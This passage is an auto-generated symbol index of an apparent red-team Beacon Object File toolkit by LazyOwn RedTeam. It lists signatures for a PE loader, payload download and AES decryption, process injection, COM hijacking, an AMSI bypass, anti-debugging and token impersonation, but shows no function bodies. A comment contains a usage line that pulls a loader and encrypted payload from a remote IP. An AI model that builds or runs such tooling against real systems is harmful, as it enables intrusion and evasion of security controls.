- `hook__p___argv` (line 173) `char*** __cdecl hook__p___argv(void)`
- `hook__p___wargv` (line 174) `wchar_t*** __cdecl hook__p___wargv(void)`
- `hook__p___argc` (line 175) `int* __cdecl hook__p___argc(void)`
- `hook__wgetmainargs` (line 177) `int hook__wgetmainargs(int* _Argc, wchar_t*** _Argv, wchar_t*** _Env, int _useless_, void* _useless)`
- `hook__getmainargs` (line 183) `int hook__getmainargs(int* _Argc, char*** _Argv, char*** _Env, int _useless_, void* _useless)`
- `hookexit` (line 189) `int __cdecl hookexit(int status)`
- `hookExitProcess` (line 200) `void __stdcall hookExitProcess(UINT statuscode)`
- `masqueradeCmdline` (line 207) `void masqueradeCmdline()` - *================================ MASCARADA ================================*
- `GetNTHeaders` (line 304) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE UTILS (SIN CAMBIOS NECESARIOS) ================================*
- `GetPEDirectory` (line 316) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 326) `BOOL RepairIAT(PVOID modulePtr)`
- `my_stricmp` (line 383) `my_stricmp(func_name, "exit") == 0 ||
                    my_stricmp(func_name, "_Exit") == 0 ||
...`
- `RunPE` (line 404) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 410) `void PELoader(char* data, DWORD datasize)`
- `GetData` (line 508) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DESCARGA ================================*
- `DecryptAES` (line 701) `void DecryptAES(char* shellcode, DWORD shellcodeLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT ================================*
- `go` (line 770) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL BOF ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 47) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 50) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 65) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 66) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 67) `#define CALG_SHA_256`
- `CALG_AES_256` (line 68) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 70) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 71) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 72) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 73) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 74) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 75) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 76) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_BASE_RELOCATION_ENTRY` (line 40)
- `_MODULEINFO` (line 52)
- `DATA` (line 35) - *================================ TIPOS MANUALES ================================*

**Type_Aliases:**
- `12` (line 39) `typedef struct _BASE_RELOCATION_ENTRY { WORD Offset : 12;`
- `NTSTATUS` (line 44) `typedef LONG NTSTATUS;`
- `lpBaseOfDll` (line 51) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;` - *define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)*
- `HCRYPTPROV` (line 57) `typedef ULONG_PTR HCRYPTPROV;`
- `HCRYPTHASH` (line 59) `typedef ULONG_PTR HCRYPTHASH;`
- `HCRYPTKEY` (line 60) `typedef ULONG_PTR HCRYPTKEY;`
- `HINTERNET` (line 61) `typedef void* HINTERNET;`
- `ALG_ID` (line 62) `typedef WORD ALG_ID;`
- `INTERNET_PORT` (line 63) `typedef WORD INTERNET_PORT;`

**Variables:**
- `__imp_LoadLibraryA` (line 29) `extern PVOID __imp_LoadLibraryA;` - *You should have received a copy of the icense along with Black Basalt Beacon BOF LazyLoader.  If not, see <https://lazyown.ct.ws/>. Copyright (c) LazyOwn RedTeam 2025. All rights reserved.  define WIN32_LEAN_AND_MEAN include <windows.h> include "beacon.h" ================================= Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80 cipher.bin key.bin ================================= ================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 30) `extern PVOID __imp_GetProcAddress;`

#### `loader2.c`
**Path:** `loader2.c`

**Functions:**
- `IsMemoryReadableSafe` (line 93) `static BOOLEAN IsMemoryReadableSafe(LPVOID ptr, SIZE_T size)` - *=============== SAFE MEMORY VALIDATION ===============*
- `CorrectedAPCBasedInjection` (line 128) `static BOOLEAN CorrectedAPCBasedInjection(DWORD target_pid, LPVOID shellcode, SIZE_T shellcode_size)` - *=============== CORRECTED APC-BASED INJECTION (NOT TRULY THREADLESS) ===============*
- `FunctionalCOMHijack` (line 226) `static BOOLEAN FunctionalCOMHijack()` - *=============== FUNCTIONAL COM HIJACKING WITH TRIGGER ===============*
- `EnhancedVectoredExceptionHandler` (line 319) `static LONG WINAPI EnhancedVectoredExceptionHandler(PEXCEPTION_POINTERS ExceptionInfo)` - *=============== ENHANCED VEH HANDLER WITH ANTI-DEBUGGING ===============*
- `EnhancedAMSIBypass` (line 379) `static BOOLEAN EnhancedAMSIBypass()` - *=============== ENHANCED AMSI BYPASS ===============*
- `EnhancedMemoryFluctuationWithAdvancedVEH` (line 421) `static BOOLEAN EnhancedMemoryFluctuationWithAdvancedVEH()` - *=============== ENHANCED MEMORY FLUCTUATION ===============*
- `main` (line 477) `int main(int argc, char* argv[])` - *=============== MAIN APPLICATION - FULLY CORRECTED ===============*

**Macros:**
- `APC_TARGET_DLL` (line 25) `#define APC_TARGET_DLL`
- `REMOTE_THREADLESS_PORT` (line 26) `#define REMOTE_THREADLESS_PORT`
- `TRIGGER_FILE` (line 27) `#define TRIGGER_FILE`
- `MALICIOUS_CLSID` (line 30) `#define MALICIOUS_CLSID`
- `MALICIOUS_INTERFACE_IID` (line 31) `#define MALICIOUS_INTERFACE_IID`
- `REGISTRY_KEY_SOFTWARE_CLASSES` (line 32) `#define REGISTRY_KEY_SOFTWARE_CLASSES`
- `TRIGGER_CLASS` (line 33) `#define TRIGGER_CLASS`
- `VEH_EXCEPTION_CODE` (line 36) `#define VEH_EXCEPTION_CODE`
- `VEH_NONCONTINUABLE` (line 37) `#define VEH_NONCONTINUABLE`
- `VEH_SINGLE_STEP` (line 38) `#define VEH_SINGLE_STEP`

#### `loader_fluc.c`
**Path:** `loader_fluc.c`
**File Doc:** *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*

**Functions:**
- `my_memcpy` (line 92) `static void* my_memcpy(void* d, const void* s, SIZE_T n)` - *================================ AUX CRT-FREE ================================*
- `my_stricmp` (line 93) `static int my_stricmp(const char* a, const char* b)`
- `VEH` (line 98) `static LONG CALLBACK VEH(PEXCEPTION_POINTERS p)` - *================================ VEH ================================*
- `InstallHook` (line 122) `static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup)` - *================================ TRAMPOLÍN + HOOK SLEEP ================================*
- `RemoveHook` (line 137) `static void RemoveHook(BYTE* target, BYTE* backup)`
- `HookedSleep` (line 144) `static void WINAPI HookedSleep(DWORD ms)`
- `GetNTHeaders` (line 173) `char* GetNTHeaders(char* pe_buffer)` - *================================ PE LOADER (YA LO TENÍAS) ================================*
- `GetPEDirectory` (line 184) `IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id)`
- `RepairIAT` (line 193) `BOOL RepairIAT(PVOID modulePtr)`
- `RunPE` (line 243) `DWORD WINAPI RunPE(LPVOID lpParameter)`
- `PELoader` (line 249) `void PELoader(char* data, DWORD datasize)`
- `DecryptAES` (line 361) `void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen)` - *================================ AES DECRYPT (YA LO TENÍAS) ================================*
- `GetData` (line 405) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...` - *================================ DOWNLOAD (YA LO TENÍAS) ================================*
- `ParseArgs` (line 494) `static void ParseArgs(const char* args, int alen, char* host, int* port, char* pe, char* key, BOO...` - *================================ PARSER ARGS ================================*
- `go` (line 523) `void go(char *args, int alen)` - *================================ GO ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 1) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 38) `#define NT_SUCCESS(Status)`
- `NtCurrentProcess` (line 39) `#define NtCurrentProcess()`
- `PROV_RSA_AES` (line 41) `#define PROV_RSA_AES`
- `CRYPT_VERIFYCONTEXT` (line 42) `#define CRYPT_VERIFYCONTEXT`
- `CALG_SHA_256` (line 43) `#define CALG_SHA_256`
- `CALG_AES_256` (line 44) `#define CALG_AES_256`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 46) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 47) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 48) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 49) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 50) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 51) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 52) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_MODULEINFO` (line 36)
- `DATA` (line 77) - *================================ TIPOS ================================*
- `SLEEP_HOOK` (line 78)
- `FLUX_CTX` (line 79)

**Type_Aliases:**
- `HINTERNET` (line 8) `typedef void* HINTERNET;` - *================================ TIPOS DE WINDOWS FALTANTES (BOF) ================================*
- `HCRYPTPROV` (line 9) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 10) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 11) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 12) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 13) `typedef WORD ALG_ID;`
- `LPCWSTR` (line 14) `typedef const wchar_t* LPCWSTR;`
- `LPWSTR` (line 15) `typedef wchar_t* LPWSTR;`
- `LPCSTR` (line 16) `typedef const char* LPCSTR;`
- `LPSTR` (line 17) `typedef char* LPSTR;`
- `LONG` (line 18) `typedef long LONG;`
- `DWORD` (line 19) `typedef unsigned long DWORD;`
- `WORD` (line 20) `typedef unsigned short WORD;`
- `LPVOID` (line 21) `typedef void* LPVOID;`
- `HANDLE` (line 22) `typedef void* HANDLE;`
- `BOOL` (line 23) `typedef int BOOL;`
- `UINT` (line 24) `typedef unsigned int UINT;`
- `DWORD_PTR` (line 25) `typedef unsigned long long DWORD_PTR;`
- `LPDWORD` (line 26) `typedef DWORD* LPDWORD;`
- `LPBYTE` (line 27) `typedef BYTE* LPBYTE;`
- `LPCVOID` (line 28) `typedef const void* LPCVOID;`
- `HINTERNET` (line 29) `typedef void* HINTERNET;`
- `HCRYPTPROV` (line 30) `typedef void* HCRYPTPROV;`
- `HCRYPTHASH` (line 31) `typedef void* HCRYPTHASH;`
- `HCRYPTKEY` (line 32) `typedef void* HCRYPTKEY;`
- `NTSTATUS` (line 33) `typedef ULONG NTSTATUS;`
- `ALG_ID` (line 34) `typedef WORD ALG_ID;`
- `LPDWORD_PTR` (line 35) `typedef DWORD_PTR* LPDWORD_PTR;`
- `lpBaseOfDll` (line 36) `typedef struct _MODULEINFO { LPVOID lpBaseOfDll;`

**Variables:**
- `__imp_LoadLibraryA` (line 57) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS (BOF) ================================*
- `__imp_GetProcAddress` (line 58) `extern PVOID __imp_GetProcAddress;`
- `__imp_VirtualAlloc` (line 59) `extern PVOID __imp_VirtualAlloc;`
- `__imp_VirtualFree` (line 60) `extern PVOID __imp_VirtualFree;`
- `__imp_VirtualProtect` (line 61) `extern PVOID __imp_VirtualProtect;`
- `__imp_Sleep` (line 62) `extern PVOID __imp_Sleep;`
- `__imp_CreateThread` (line 63) `extern PVOID __imp_CreateThread;`
- `__imp_WaitForSingleObject` (line 64) `extern PVOID __imp_WaitForSingleObject;`
- `__imp_CloseHandle` (line 65) `extern PVOID __imp_CloseHandle;`
- `__imp_MultiByteToWideChar` (line 66) `extern PVOID __imp_MultiByteToWideChar;`
- `__imp_WideCharToMultiByte` (line 67) `extern PVOID __imp_WideCharToMultiByte;`
- `__imp_LocalAlloc` (line 68) `extern PVOID __imp_LocalAlloc;`
- `__imp_LocalFree` (line 69) `extern PVOID __imp_LocalFree;`
- `__imp_RtlZeroMemory` (line 70) `extern PVOID __imp_RtlZeroMemory;`
- `__imp_RtlCopyMemory` (line 71) `extern PVOID __imp_RtlCopyMemory;`
- `__imp_GetCurrentProcess` (line 72) `extern PVOID __imp_GetCurrentProcess;`

#### `shellcodeloader.c`
**Path:** `shellcodeloader.c`

**Functions:**
- `my_memcpy` (line 123) `static void* my_memcpy(void* dst, const void* src, size_t len)` - *================================ FUNCIONES AUXILIARES ================================*
- `my_strlen` (line 130) `static int my_strlen(const char* str)`
- `my_atoi` (line 136) `static int my_atoi(const char* str)`
- `ParseArgs` (line 145) `static void ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...`
- `HashStringFowlerNollVoVariant1aA` (line 185) `ULONG HashStringFowlerNollVoVariant1aA(LPCSTR String)` - *================================ HASHING FNV-1a ================================*
- `HashStringFowlerNollVoVariant1aW` (line 194) `ULONG HashStringFowlerNollVoVariant1aW(LPCWSTR String)`
- `_GetModuleHandle` (line 206) `HMODULE _GetModuleHandle(ULONG dllHash)` - *================================ RESOLUCIÓN MANUAL DE MÓDULOS Y FUNCIONES ================================*
- `_GetProcAddress` (line 223) `FARPROC _GetProcAddress(HMODULE dllBase, ULONG funcHash)`
- `GetData` (line 269) `DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...`
- `findMemoryHole` (line 392) `UINT_PTR findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)` - *================================ BÚSQUEDA DE MEMORY HOLE ================================*
- `go` (line 419) `void go(char *args, int alen)` - *================================ FUNCIÓN PRINCIPAL ================================*

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 33) `#define WIN32_LEAN_AND_MEAN`
- `NT_SUCCESS` (line 48) `#define NT_SUCCESS(Status)`
- `InitializeObjectAttributes` (line 71) `#define InitializeObjectAttributes(p, n, a, r, s)`
- `WINHTTP_ACCESS_TYPE_DEFAULT_PROXY` (line 261) `#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY`
- `WINHTTP_NO_PROXY_NAME` (line 262) `#define WINHTTP_NO_PROXY_NAME`
- `WINHTTP_NO_PROXY_BYPASS` (line 263) `#define WINHTTP_NO_PROXY_BYPASS`
- `WINHTTP_NO_REFERER` (line 264) `#define WINHTTP_NO_REFERER`
- `WINHTTP_DEFAULT_ACCEPT_TYPES` (line 265) `#define WINHTTP_DEFAULT_ACCEPT_TYPES`
- `WINHTTP_NO_ADDITIONAL_HEADERS` (line 266) `#define WINHTTP_NO_ADDITIONAL_HEADERS`
- `WINHTTP_NO_REQUEST_DATA` (line 267) `#define WINHTTP_NO_REQUEST_DATA`

**Structs:**
- `_CLIENT_ID` (line 51)
- `_UNICODE_STRING` (line 56)
- `_OBJECT_ATTRIBUTES` (line 62)
- `_PEB_LDR_DATA` (line 83) - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `_LDR_MODULE` (line 89)
- `_PEB` (line 105)
- `DATA` (line 255) - *================================ DESCARGA (reutilizada de tu loader) ================================*

**Type_Aliases:**
- `NTSTATUS` (line 46) `typedef LONG NTSTATUS;` - *================================ TIPOS NECESARIOS ================================*
- `UniqueProcess` (line 50) `typedef struct _CLIENT_ID { PVOID UniqueProcess;` - *ifndef NT_SUCCESS define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0) endif*
- `Length` (line 55) `typedef struct _UNICODE_STRING { USHORT Length;`
- `Length` (line 61) `typedef struct _OBJECT_ATTRIBUTES { ULONG Length;`
- `Reserved1` (line 83) `typedef struct _PEB_LDR_DATA { BYTE Reserved1[8];` - *================================ ESTRUCTURAS DE PEB (para _GetModuleHandle) ================================*
- `InLoadOrderModuleList` (line 88) `typedef struct _LDR_MODULE { LIST_ENTRY InLoadOrderModuleList;`
- `Reserved1` (line 104) `typedef struct _PEB { BYTE Reserved1[2];`
- `HINTERNET` (line 259) `typedef void* HINTERNET;`

**Variables:**
- `__imp_LoadLibraryA` (line 40) `extern PVOID __imp_LoadLibraryA;` - *================================ IMPORTS DIRECTOS ================================*
- `__imp_GetProcAddress` (line 41) `extern PVOID __imp_GetProcAddress;`

#### `sudo.c`
**Path:** `sudo.c`

**Functions:**
- `my_stricmp` (line 46) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 59) `void go(char *args, int alen)`
- `my_stricmp` (line 278) `static int my_stricmp(const char* s1, const char* s2)`
- `go` (line 291) `void go(char *args, int alen)`

**Macros:**
- `WIN32_LEAN_AND_MEAN` (line 20) `#define WIN32_LEAN_AND_MEAN`
- `TH32CS_SNAPPROCESS` (line 31) `#define TH32CS_SNAPPROCESS`
- `TH32CS_SNAPPROCESS` (line 263) `#define TH32CS_SNAPPROCESS`

**Structs:**
- `tagPROCESSENTRY32` (line 33)
- `tagPROCESSENTRY32` (line 265)

**Type_Aliases:**
- `dwSize` (line 32) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*
- `dwSize` (line 264) `typedef struct tagPROCESSENTRY32 { DWORD dwSize;` - *define TH32CS_SNAPPROCESS 0x00000002*

**Variables:**
- `__imp_LoadLibraryA` (line 25) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 26) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 27) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 28) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 29) `extern PVOID __imp_RevertToSelf;`
- `__imp_LoadLibraryA` (line 257) `extern PVOID __imp_LoadLibraryA;` - *Símbolos garantizados en g_symbol_table*
- `__imp_GetProcAddress` (line 258) `extern PVOID __imp_GetProcAddress;`
- `__imp_CloseHandle` (line 259) `extern PVOID __imp_CloseHandle;`
- `__imp_ImpersonateLoggedOnUser` (line 260) `extern PVOID __imp_ImpersonateLoggedOnUser;`
- `__imp_RevertToSelf` (line 261) `extern PVOID __imp_RevertToSelf;`

### H (1 files)

#### `beacon.h`
**Path:** `beacon.h`

**Imported by:** `getsystem.c`, `loader.c`, `loader_fluc.c`, `shellcodeloader.c`, `sudo.c`

**Macros:**
- `BEACON_H` (line 2) `#define BEACON_H`
- `CALLBACK_OUTPUT` (line 22) `#define CALLBACK_OUTPUT`
- `CALLBACK_ERROR` (line 23) `#define CALLBACK_ERROR`

**Structs:**
- `datap` (line 6)

### SH (1 files)

#### `build.sh`
**Path:** `build.sh`

*No symbols extracted*
